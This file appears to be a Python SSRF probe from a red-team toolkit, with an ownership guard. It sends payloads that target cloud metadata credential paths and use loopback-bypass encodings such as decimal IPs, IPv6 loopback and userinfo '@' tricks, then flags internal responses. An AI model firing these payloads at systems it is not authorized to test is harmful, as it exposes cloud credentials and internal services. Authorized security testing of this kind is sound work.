"""SSRF probe: ask a URL parameter to fetch internal addresses and classify the answers."""

from __future__ import annotations

from dataclasses import dataclass, field

import requests

from redteam.http import GuardedSession
from redteam.report import Finding, Report

# Strings that only an internal service returns (never part of the payloads themselves).
INTERNAL_MARKERS = ("SecretAccessKey", "internal-metadata-service", "database")
DEFAULT_PAYLOADS = (
    "http://127.0.0.1:8169/latest/meta-data/iam/security-credentials/lab-role",
    "http://localhost:8169/",
    "http://169.254.169.254/latest/meta-data/",
    "http://2130706433:8169/",
    "http://[::1]:8169/",
    "http://example.com@127.0.0.1:8169/",
    "http://127.0.0.1:5000/health",
)


@dataclass
class SsrfConfig:
    url: str
    param: str = "url"
    payloads: tuple[str, ...] = field(default=DEFAULT_PAYLOADS)


def probe(config: SsrfConfig, i_own_this_target: bool = False) -> Report:
    session = GuardedSession(i_own_this_target, timeout=15)
    report = Report("ssrf-probe", f"{config.url} [{config.param}]")
    blocked = 0
    for payload in config.payloads:
        try:
            response = session.get(config.url, params={config.param: payload})
        except requests.RequestException as exc:
            report.notes.append(f"{payload} : {exc.__class__.__name__}")
            continue
        if response.status_code in (400, 403):
            blocked += 1
            continue
        # The page may echo the payload (form value, error): ignore it before matching.
        body = response.text.replace(payload, "")
        marker = next((m for m in INTERNAL_MARKERS if m in body), None)
        if marker:
            report.add(
                Finding(
                    "ssrf",
                    "critical",
                    "Ressource interne atteinte par le serveur",
                    config.url,
                    f"{payload} -> HTTP {response.status_code}, contient « {marker} »",
                )
            )
        else:
            report.notes.append(f"{payload} -> HTTP {response.status_code} (indéterminé)")
    report.notes.append(f"{blocked}/{len(config.payloads)} charges refusées par le serveur")
    return report
